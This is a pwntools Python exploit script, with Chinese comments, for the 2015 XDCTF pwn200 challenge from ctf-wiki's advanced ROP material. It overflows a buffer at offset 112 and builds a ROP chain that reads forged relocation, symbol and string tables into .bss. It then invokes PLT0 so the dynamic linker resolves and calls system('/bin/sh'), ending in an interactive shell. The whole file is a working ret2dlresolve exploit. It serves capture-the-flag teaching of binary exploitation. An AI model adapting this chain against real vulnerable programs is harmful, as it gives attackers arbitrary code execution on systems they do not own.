#!/usr/bin/env python3
# ret2dlresolve（2015 XDCTF pwn200）
# 目标二进制：ctf-wiki 高级 ROP 专题的 pwn200 附件（与课件/ctf-wiki 地址一致）
#
# 程序里既没有 system 也没有 "/bin/sh"。做法：先用一次 read 把伪造的
# .rel.plt / .dynsym / .dynstr 结构写进可写的 .bss，然后调用 PLT0，
# 让动态链接器按我们伪造的表项自己解析出 system 并调用。
# 目标二进制为 ctf-wiki/ctf-challenges 的 pwn200（偏移 0x6c+4 = 112）。
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2dlresolve')

# data_addr 用 pwntools 的默认值（.bss 之后 0x800，落在同一个可写页）
dlresolve = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])

rop = ROP(elf)
rop.read(0, dlresolve.data_addr, len(dlresolve.payload))   # 把伪造结构读进 .bss
rop.ret2dlresolve(dlresolve)                               # 调 PLT0，解析并调用 system("/bin/sh")

log.info('data_addr = %#x, reloc_index = %#x, fake structures = %d bytes',
         dlresolve.data_addr, dlresolve.reloc_index, len(dlresolve.payload))
print(rop.dump())

offset = 112
payload = b'A' * offset + rop.chain()
payload = payload.ljust(256, b'A')      # vuln 里是 read(0, buf, 256)

io = process('./ret2dlresolve')
io.recvuntil(b'Welcome to XDCTF2015~!')
# 一次发完：第一条 read 正好吃掉 256 字节，ROP 里的 read 再吃后面的伪造结构
io.send(payload + dlresolve.payload)
io.interactive()
